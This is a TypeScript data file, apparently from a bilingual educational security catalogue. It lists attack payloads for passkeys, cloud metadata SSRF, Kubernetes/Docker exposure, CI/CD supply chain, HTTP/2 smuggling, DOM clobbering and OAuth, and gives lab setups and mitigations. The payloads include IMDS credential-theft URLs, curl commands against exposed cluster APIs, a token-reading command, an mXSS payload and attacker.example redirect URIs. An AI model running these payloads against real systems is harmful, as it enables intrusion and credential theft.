import type { PayloadCategory } from "./attack-payloads"

// ============================================================================
//  Web moderna 2026 — autenticación (Passkeys/WebAuthn), cloud/contenedores,
//  supply-chain/CI-CD, HTTP/2-3 smuggling, DOM clobbering y OAuth moderno.
//  Bilingüe (en/es), educativo, con laboratorio reproducible y mitigaciones.
// ============================================================================

const AUTH_COLOR = "bg-emerald-500/10 text-emerald-400 border-emerald-500/20"
const CLOUD_COLOR = "bg-amber-500/10 text-amber-400 border-amber-500/20"
const SUPPLY_COLOR = "bg-lime-500/10 text-lime-400 border-lime-500/20"
const ADDED = "2026-12-12"

// ─── Passkeys / WebAuthn / FIDO2 ────────────────────────────────────────────
export const passkeyWebauthn: PayloadCategory = {
  id: "passkeys-webauthn",
  title: { en: "Passkeys / WebAuthn — Downgrade & Recovery", es: "Passkeys / WebAuthn — Downgrade y Recuperación" },
  description: {
    en: "Passkeys resist phishing at the protocol level; real attacks target the fallback and account recovery. Assessment techniques (not an exploit).",
    es: "Las passkeys resisten phishing a nivel de protocolo; los ataques reales atacan el fallback y la recuperación de cuenta. Técnicas de evaluación (no exploit).",
  },
  tag: "Passkeys / WebAuthn",
  tagColor: AUTH_COLOR,
  tech: ["webauthn"],
  added: ADDED,
  payloads: [
    "Downgrade: the site offers 'use password' if the passkey 'fails' -> test for a weak fallback.",
    "Fake error: 'Your environment doesn't support passkeys, enter your password' (AiTM proxy forces fallback).",
    "Recovery abuse: can you reset via SMS/email OTP and bypass the passkey? (common weak point).",
    "AiTM relay: verify the RP rejects assertions generated on the proxy's domain (origin/rpId).",
    "Origin/rpId check: send an assertion with an rpId that doesn't match the origin -> must fail.",
    "Cross-device (hybrid/caBLE): test whether you can sign in without real Bluetooth proximity.",
    "Synced vs device-bound: does the account allow synced passkeys where high assurance is required?",
    "Enumeration: does the login API reveal whether a user has registered passkeys?",
    "Autofill/conditional UI: check for credential leaks via misconfigured silent mediation.",
    "Mixed: passkey active but password still valid -> attacker ignores the passkey and uses the password.",
  ],
  lab: {
    en: "Use a lab relying party (e.g. webauthn.io or a local demo) with fictitious credentials. Register a passkey and test: (1) an assertion with wrong origin/rpId is rejected; (2) whether a weaker recovery/fallback flow exists. Never attack real accounts.",
    es: "Usa una relying party de laboratorio (p. ej. webauthn.io o un demo local) con credenciales ficticias. Registra una passkey y prueba: (1) que una aserción con origin/rpId incorrecto se rechaza; (2) si existe un flujo de recuperación/fallback más débil. No ataques cuentas reales.",
  },
  mitigation: {
    en: "Remove or harden weak fallbacks (SMS/OTP/password); strictly verify origin and rpId; harden account recovery (the weakest link); prefer device-bound passkeys for high assurance; avoid user enumeration; log/alert downgrade attempts.",
    es: "Elimina o endurece los fallbacks débiles (SMS/OTP/contraseña); verifica estrictamente origin y rpId; endurece la recuperación de cuenta (el eslabón más débil); prefiere passkeys device-bound para alta seguridad; evita enumeración de usuarios; registra/alerta intentos de downgrade.",
  },
  references: [
    { label: "W3C — Web Authentication (WebAuthn) Level 3", url: "https://www.w3.org/TR/webauthn-3/" },
    { label: "FIDO Alliance", url: "https://fidoalliance.org/" },
    { label: "NCSC — FIDO2 vs traditional credentials (2026)", url: "https://www.ncsc.gov.uk/" },
    { label: "Netcraft — Phishing after passkeys", url: "https://netcraft.com/blog/phishing-after-passkeys-what-attacks-to-expect" },
  ],
}

// ─── Cloud — SSRF a metadata (IMDS) ─────────────────────────────────────────
export const cloudMetadataSSRF: PayloadCategory = {
  id: "cloud-metadata-ssrf",
  title: { en: "Cloud — SSRF to Metadata (IMDS)", es: "Cloud — SSRF a Metadata (IMDS)" },
  description: {
    en: "When an SSRF reaches the cloud provider's metadata service it can steal the instance's temporary credentials. Standard documented endpoints.",
    es: "Cuando un SSRF alcanza el servicio de metadatos del proveedor cloud, puede robar credenciales temporales de la instancia. Endpoints estándar documentados.",
  },
  tag: "Cloud / Container",
  tagColor: CLOUD_COLOR,
  tech: ["aws", "gcp", "azure"],
  added: ADDED,
  payloads: [
    "AWS IMDSv1: http://169.254.169.254/latest/meta-data/",
    "AWS IAM creds: http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "AWS IMDSv2 (token): PUT http://169.254.169.254/latest/api/token  -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'",
    "AWS IMDSv2 (use): GET /latest/meta-data/  -H 'X-aws-ec2-metadata-token: <token>'",
    "GCP: http://metadata.google.internal/computeMetadata/v1/  -H 'Metadata-Flavor: Google'",
    "GCP token: http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "Azure: http://169.254.169.254/metadata/instance?api-version=2021-02-01  -H 'Metadata: true'",
    "Azure token: http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/",
    "DNS/decimal bypass: http://2852039166/  (= 169.254.169.254)",
    "IPv6/enclosed bypass: http://[::ffff:169.254.169.254]/",
    "Redirect/gopher: use an open-redirect or gopher:// to reach 169.254.169.254 from the SSRF.",
    "DigitalOcean: http://169.254.169.254/metadata/v1/  |  Alibaba: http://100.100.100.200/latest/meta-data/",
  ],
  lab: {
    en: "Reproduce the pattern in a lab: run a local endpoint that mimics IMDS (returns fictitious credentials at /latest/meta-data/iam/...) and an SSRF-vulnerable app that consumes it. Alternative: PortSwigger SSRF labs. Never query metadata of someone else's cloud account.",
    es: "Reproduce el patrón en un laboratorio: levanta un endpoint local que simule IMDS (devuelve credenciales ficticias en /latest/meta-data/iam/...) y una app vulnerable a SSRF que lo consuma. Alternativa: labs de SSRF de PortSwigger. No consultes metadatos de cuentas cloud ajenas.",
  },
  mitigation: {
    en: "Require IMDSv2 (hop-limit 1, token session) and disable IMDSv1; segment egress; validate/allow-list URLs and resolve+block internal ranges (169.254/16, metadata.google.internal); don't follow redirects to internal targets; rotate instance credentials.",
    es: "Exige IMDSv2 (hop-limit 1, sesión con token) y desactiva IMDSv1; segmenta egress; valida/allow-list de URLs y resuelve+bloquea rangos internos (169.254/16, metadata.google.internal); no sigas redirects a destinos internos; rota credenciales de instancia.",
  },
  references: [
    { label: "OWASP — SSRF Prevention Cheat Sheet", url: "https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" },
    { label: "PortSwigger — SSRF labs", url: "https://portswigger.net/web-security/ssrf" },
  ],
}

// ─── Contenedores & Kubernetes ──────────────────────────────────────────────
export const containerK8s: PayloadCategory = {
  id: "container-k8s",
  title: { en: "Containers & Kubernetes — Exposure", es: "Contenedores & Kubernetes — Exposición" },
  description: {
    en: "Exposure and escape in Docker/Kubernetes: sockets, anonymous API, kubelet and Actuator. For auditing your own/authorized clusters.",
    es: "Exposición y escape en Docker/Kubernetes: sockets, API anónima, kubelet y Actuator. Para auditoría de clústeres propios/autorizados.",
  },
  tag: "Cloud / Container",
  tagColor: CLOUD_COLOR,
  tech: ["k8s", "docker"],
  added: ADDED,
  payloads: [
    "Exposed Docker socket: curl --unix-socket /var/run/docker.sock http://localhost/version",
    "Docker TCP without TLS: curl http://TARGET:2375/version  (open Docker API -> full host control)",
    "Anonymous K8s API: curl -k https://TARGET:6443/api/v1/namespaces/default/pods",
    "Kubelet read-only: curl -k https://TARGET:10250/pods  (if allowAnonymous)",
    "Kubelet exec: POST to /run/<ns>/<pod>/<container> with a command (if poorly protected).",
    "Exposed etcd: ETCDCTL_API=3 etcdctl --endpoints=TARGET:2379 get / --prefix --keys-only",
    "Spring Boot Actuator: /actuator/env , /actuator/heapdump , /actuator/jolokia (leak / RCE).",
    "Dangerous mount: container with hostPath / or --privileged -> escape to the host.",
    "Service account token: cat /var/run/secrets/kubernetes.io/serviceaccount/token (inside a pod).",
    "Metadata from pod: curl http://169.254.169.254/ (if the pod can reach the node's IMDS).",
  ],
  lab: {
    en: "Create a local cluster (kind/minikube) or local Docker with fictitious data. Deliberately expose the API/kubelet in an isolated environment and practice enumeration; try a hostPath pod to understand the escape. Never against infrastructure that isn't yours.",
    es: "Crea un clúster local (kind/minikube) o Docker local con datos ficticios. Expón deliberadamente la API/kubelet en un entorno aislado y practica la enumeración; prueba un pod con hostPath para entender el escape. Nunca contra infraestructura que no sea tuya.",
  },
  mitigation: {
    en: "Don't expose the Docker socket/API or the K8s API to the network; TLS + authn/authz (RBAC), disable anonymous kubelet access; avoid --privileged/hostPath; use Pod Security Admission, network policies and minimal service-account tokens; restrict Actuator and IMDS from pods.",
    es: "No expongas el socket/API de Docker ni la API de K8s a la red; TLS + authn/authz (RBAC), desactiva acceso anónimo del kubelet; evita --privileged/hostPath; usa Pod Security Admission, políticas de red y mínimos tokens de service account; restringe Actuator e IMDS desde pods.",
  },
  references: [
    { label: "Kubernetes — Securing a Cluster", url: "https://kubernetes.io/docs/tasks/administer-cluster/securing-a-cluster/" },
    { label: "CIS Kubernetes Benchmark", url: "https://www.cisecurity.org/benchmark/kubernetes" },
  ],
}

// ─── Supply chain / CI-CD ───────────────────────────────────────────────────
export const supplyChainCICD: PayloadCategory = {
  id: "supply-chain-cicd",
  title: { en: "Supply Chain / CI-CD", es: "Supply Chain / CI-CD" },
  description: {
    en: "Supply-chain failures (3rd in OWASP Top 10 web 2025): dependency confusion, typosquatting and insecure CI/CD ('pwn requests').",
    es: "Fallos de cadena de suministro (3º en OWASP Top 10 web 2025): dependency confusion, typosquatting y CI/CD inseguro ('pwn requests').",
  },
  tag: "Supply Chain",
  tagColor: SUPPLY_COLOR,
  tech: ["cicd"],
  added: ADDED,
  payloads: [
    "Dependency confusion: publish an internal package 'acme-internal-utils' on the public registry with a higher version.",
    "Typosquatting: 'reqeusts', 'expresss', 'lodahs' - names similar to popular packages.",
    "npm install scripts: 'preinstall'/'postinstall' that run code on install (review first).",
    "GitHub Actions 'pwn request': pull_request_target + checkout of the PR + running fork code.",
    "Workflow secrets: ${{ secrets.X }} exposed to a step an attacker can influence.",
    "Unpinned actions: using 'actions/checkout@v4' without pinning to a SHA -> moving-tag/compromise risk.",
    "Poisoned pipeline (PPE): modify the build to inject malicious artifacts.",
    "Self-hosted runner exposed to public repos -> running third-party code.",
    "CI cache poisoning: poison the dependency cache shared between jobs.",
    "Lockfile injection: alter package-lock/pnpm-lock to point to a malicious tarball.",
  ],
  lab: {
    en: "Create a lab repo with a workflow using pull_request_target and check, from your own test fork, which secrets/permissions get exposed. Publish a fictitious 'internal' package to a private test registry (local Verdaccio) to understand dependency confusion. All with your own accounts/data.",
    es: "Crea un repo de laboratorio con un workflow que use pull_request_target y comprueba, desde un fork de prueba tuyo, qué secretos/permisos quedan expuestos. Publica un paquete 'interno' ficticio en un registro privado de pruebas (Verdaccio local) para entender dependency confusion. Todo con cuentas/datos propios.",
  },
  mitigation: {
    en: "Pin dependencies (and actions to SHA); use private scopes/registries and provenance checks; avoid pull_request_target with checkout of untrusted code; minimal GITHUB_TOKEN permissions; isolate runners; sign artifacts (SLSA/Sigstore) and review install scripts.",
    es: "Fija dependencias (y actions a SHA); usa scopes/registros privados y verificación de origen; evita pull_request_target con checkout de código no confiable; mínimos permisos de GITHUB_TOKEN; aísla runners; firma artefactos (SLSA/Sigstore) y revisa install scripts.",
  },
  references: [
    { label: "OWASP Top 10 2025 — A03 Supply Chain Failures", url: "https://owasp.org/Top10/" },
    { label: "GitHub — Security hardening for GitHub Actions", url: "https://docs.github.com/en/actions/security-guides/security-hardening-for-github-actions" },
    { label: "SLSA — Supply-chain Levels for Software Artifacts", url: "https://slsa.dev/" },
  ],
}

// ─── HTTP/2 & HTTP/3 request smuggling (tag existente "HTTP Smuggling") ──────
export const http2Smuggling: PayloadCategory = {
  id: "http2-smuggling",
  title: { en: "HTTP/2 & HTTP/3 — Request Smuggling", es: "HTTP/2 & HTTP/3 — Request Smuggling" },
  description: {
    en: "Modern smuggling over HTTP/2: downgrade to HTTP/1 at the back-end, H2.CL / H2.TE and request splitting via badly validated pseudo-headers.",
    es: "Smuggling moderno sobre HTTP/2: downgrade a HTTP/1 en el back-end, H2.CL / H2.TE y request splitting por pseudo-headers mal validados.",
  },
  tag: "HTTP Smuggling",
  tagColor: "bg-red-500/10 text-red-400 border-red-500/20",
  tech: ["http"],
  added: ADDED,
  payloads: [
    "H2.CL: HTTP/2 request with a false Content-Length the HTTP/1 back-end honors after downgrade.",
    "H2.TE: inject Transfer-Encoding: chunked via HTTP/2 to a back-end that downgrades.",
    "Request splitting via header injection: a header value with \\r\\n that creates a 2nd request.",
    "CRLF in pseudo-header :path or :authority (if the front-end doesn't validate).",
    "Malformed :method/:scheme smuggling to desync front/back.",
    "0.CL desync (HTTP/1.1): back-end ignores CL on certain methods -> desync.",
    "Client-side desync: a poisoned response affecting subsequent requests on the same socket.",
    "Test with 'HTTP Request Smuggler' (Burp extension) against your lab environment.",
  ],
  lab: {
    en: "Use the free 'HTTP request smuggling' and 'Advanced request smuggling' labs from PortSwigger Web Security Academy (they include HTTP/2 scenarios). Reproduce H2.CL/H2.TE with the HTTP Request Smuggler extension in your own environment.",
    es: "Usa los labs gratuitos de 'HTTP request smuggling' y 'Advanced request smuggling' de PortSwigger Web Security Academy (incluyen escenarios HTTP/2). Reproduce H2.CL/H2.TE con la extensión HTTP Request Smuggler en tu propio entorno.",
  },
  mitigation: {
    en: "Use HTTP/2 end-to-end (avoid downgrade to HTTP/1 at the back-end); normalize/validate headers and pseudo-headers; reject ambiguous Content-Length+Transfer-Encoding; close connections on desync; update proxies/CDN.",
    es: "Usa HTTP/2 extremo a extremo (evita downgrade a HTTP/1 en el back-end); normaliza/valida cabeceras y pseudo-headers; rechaza Content-Length+Transfer-Encoding ambiguos; cierra conexiones ante desincronización; actualiza proxies/CDN.",
  },
  references: [
    { label: "PortSwigger — HTTP request smuggling (HTTP/2)", url: "https://portswigger.net/web-security/request-smuggling/advanced" },
  ],
}

// ─── DOM Clobbering & Trusted Types (tag existente "XSS") ───────────────────
export const domClobbering: PayloadCategory = {
  id: "dom-clobbering",
  title: { en: "DOM Clobbering & Trusted Types", es: "DOM Clobbering y Trusted Types" },
  description: {
    en: "When you can't inject script, HTML is used to 'clobber' global variables and to bypass sanitizers; notes on Trusted Types.",
    es: "Cuando no se puede inyectar script, se usa HTML para 'clobbering' de variables globales y para evadir sanitizadores; notas sobre Trusted Types.",
  },
  tag: "XSS",
  tagColor: "bg-orange-500/10 text-orange-400 border-orange-500/20",
  tech: ["browser"],
  added: ADDED,
  payloads: [
    "<a id=\"config\"><a id=\"config\" name=\"url\" href=\"https://attacker.example\">  (clobber window.config.url)",
    "<form id=\"x\"><input name=\"y\"></form>  -> x.y references the input (property clobbering).",
    "<img name=\"getElementById\">  -> clobber document.getElementById in fragile code.",
    "<a id=\"defaultAvatar\" href=\"cid:...\">  to divert a data source read as a global.",
    "<iframe name=\"self\">  / <embed name=\"top\">  to confuse navigation references.",
    "DOM-based sink: location.hash -> element.innerHTML (unsanitized) => classic DOM XSS.",
    "Sanitizer bypass via mutation (mXSS): <noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">",
    "Trusted Types bypass: look for sinks with no policy or an overly permissive default policy.",
  ],
  lab: {
    en: "Create a lab page that reads a global 'config' from the DOM and renders values in an insecure sink. Reproduce the clobbering, then apply DOMPurify + Trusted Types to see how it's blocked. Use PortSwigger 'DOM-based' labs as a complement.",
    es: "Crea una página de laboratorio que lea una 'config' global desde el DOM y renderice valores en un sink inseguro. Reproduce el clobbering y luego aplica DOMPurify + Trusted Types para ver cómo se bloquea. Usa los labs 'DOM-based' de PortSwigger como complemento.",
  },
  mitigation: {
    en: "Don't trust globals derived from the DOM; use document.getElementById on your own objects, not on window; sanitize with DOMPurify; enable Trusted Types (require-trusted-types-for 'script') and strict CSP; avoid innerHTML with untrusted data.",
    es: "No confíes en variables globales derivadas del DOM; usa document.getElementById sobre objetos propios, no sobre window; sanea con DOMPurify; activa Trusted Types (require-trusted-types-for 'script') y CSP estricta; evita innerHTML con datos no confiables.",
  },
  references: [
    { label: "OWASP — DOM Clobbering Prevention", url: "https://cheatsheetseries.owasp.org/cheatsheets/DOM_Clobbering_Prevention_Cheat_Sheet.html" },
    { label: "W3C — Trusted Types", url: "https://www.w3.org/TR/trusted-types/" },
  ],
}

// ─── OAuth 2.1 moderno (tag existente "OAuth") ──────────────────────────────
export const oauthModern: PayloadCategory = {
  id: "oauth-modern",
  title: { en: "OAuth 2.1 — Device Code & PKCE", es: "OAuth 2.1 — Device Code y PKCE" },
  description: {
    en: "Modern OAuth/OIDC attacks: device-code phishing, PKCE downgrade, lax redirect_uri and authorization-code theft.",
    es: "Ataques modernos de OAuth/OIDC: device-code phishing, PKCE downgrade, redirect_uri laxo y robo de código de autorización.",
  },
  tag: "OAuth",
  tagColor: "bg-blue-500/10 text-blue-400 border-blue-500/20",
  tech: ["oauth"],
  added: ADDED,
  payloads: [
    "Device code phishing: start a device flow and send the victim the user_code to approve.",
    "PKCE downgrade: force 'plain' as code_challenge_method if the server accepts it.",
    "Lax redirect_uri: ?redirect_uri=https://attacker.example (if matching isn't exact).",
    "redirect_uri path traversal: https://app.example/callback/../../attacker (weak normalization).",
    "Chained open redirect in redirect_uri to exfiltrate the 'code'.",
    "Missing/unvalidated state -> CSRF on the OAuth callback.",
    "Mix-up attack: an honest IdP's response used against another IdP (no iss validated).",
    "Token theft via referrer/history if the access_token travels in the URL (implicit, legacy).",
    "Scope upgrade: request broad scopes and see if consent doesn't limit them.",
  ],
  lab: {
    en: "Stand up a lab IdP (e.g. local Keycloak) with a test client. Reproduce device-code phishing between two of your own tabs, test non-exact redirect_uri values and the missing 'state'. Use fictitious accounts on your own IdP.",
    es: "Monta un IdP de laboratorio (p. ej. Keycloak local) con un cliente de pruebas. Reproduce device-code phishing entre dos pestañas tuyas, prueba redirect_uri no exactos y la falta de 'state'. Usa cuentas ficticias en tu propio IdP.",
  },
  mitigation: {
    en: "Require PKCE S256 (reject plain); EXACT redirect_uri matching; validate state and nonce; bind the 'code' to the client; validate iss (mix-up); limit and confirm scopes; for device flow, clearly show what's being approved and shorten expiry.",
    es: "Exige PKCE S256 (rechaza plain); matching EXACTO de redirect_uri; valida state y nonce; vincula el 'code' al cliente; valida iss (mix-up); limita y confirma scopes; para device flow, muestra claramente qué se aprueba y acorta expiración.",
  },
  references: [
    { label: "OAuth 2.0 Security Best Current Practice (RFC 9700)", url: "https://datatracker.ietf.org/doc/html/rfc9700" },
    { label: "OAuth 2.1 (draft)", url: "https://oauth.net/2.1/" },
  ],
}

export const modernWebCategories: PayloadCategory[] = [
  passkeyWebauthn,
  cloudMetadataSSRF,
  containerK8s,
  supplyChainCICD,
  http2Smuggling,
  domClobbering,
  oauthModern,
]
